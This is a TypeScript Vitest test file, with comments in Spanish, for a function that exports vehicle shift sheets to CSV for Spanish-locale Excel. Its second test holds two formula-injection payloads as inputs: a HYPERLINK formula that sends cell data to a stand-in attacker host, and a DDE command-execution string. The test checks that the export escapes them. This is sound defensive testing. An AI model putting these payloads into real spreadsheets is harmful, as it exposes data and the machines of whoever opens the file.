/**
 * Las planillas: el CSV para el Excel en castellano.
 */
import { describe, expect, it } from 'vitest'
import { csv, type Columna } from './excel'

type Fila = { vehiculo: string; inicioMin: number; finMin: number | null; total: number }
const columnas: Columna<Fila>[] = [
  { titulo: 'Vehículo', tipo: 'texto', valor: (f) => f.vehiculo },
  { titulo: 'Citado', tipo: 'hora', valor: (f) => f.inicioMin },
  { titulo: 'Fin', tipo: 'hora', valor: (f) => f.finMin },
  { titulo: 'Total', tipo: 'pesos', valor: (f) => f.total },
]
const lineas = (filas: Fila[]) => csv({ nombre: 'Jornadas', columnas, filas }).replace(/^﻿/, '').split('\r\n')

describe('csv', () => {
  it('las horas salen como hora (07:00), no en minutos', () => {
    expect(lineas([{ vehiculo: 'Camion Bento 121', inicioMin: 420, finMin: 990, total: 676_141.4 }])[1]).toBe('Camion Bento 121;07:00;16:30;676141')
  })

  it('un texto que empieza con = + - @ no se ejecuta como fórmula al abrirlo en Excel', () => {
    const [, a, b, c, d] = lineas([
      { vehiculo: '=HYPERLINK("https://malo.example/?d="&B2;"ver")', inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: "=cmd|' /C calc'!A0", inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: '+54 11 5555-0000', inicioMin: 420, finMin: null, total: 0 },
      { vehiculo: '@SUMA(1;2)', inicioMin: 420, finMin: null, total: 0 },
    ])
    expect(a.startsWith(`"'=HYPERLINK(`)).toBe(true)
    expect(b.startsWith(`'=cmd|`)).toBe(true)
    expect(c.startsWith(`'+54`)).toBe(true)
    expect(d.startsWith(`"'@SUMA`)).toBe(true)
  })
})
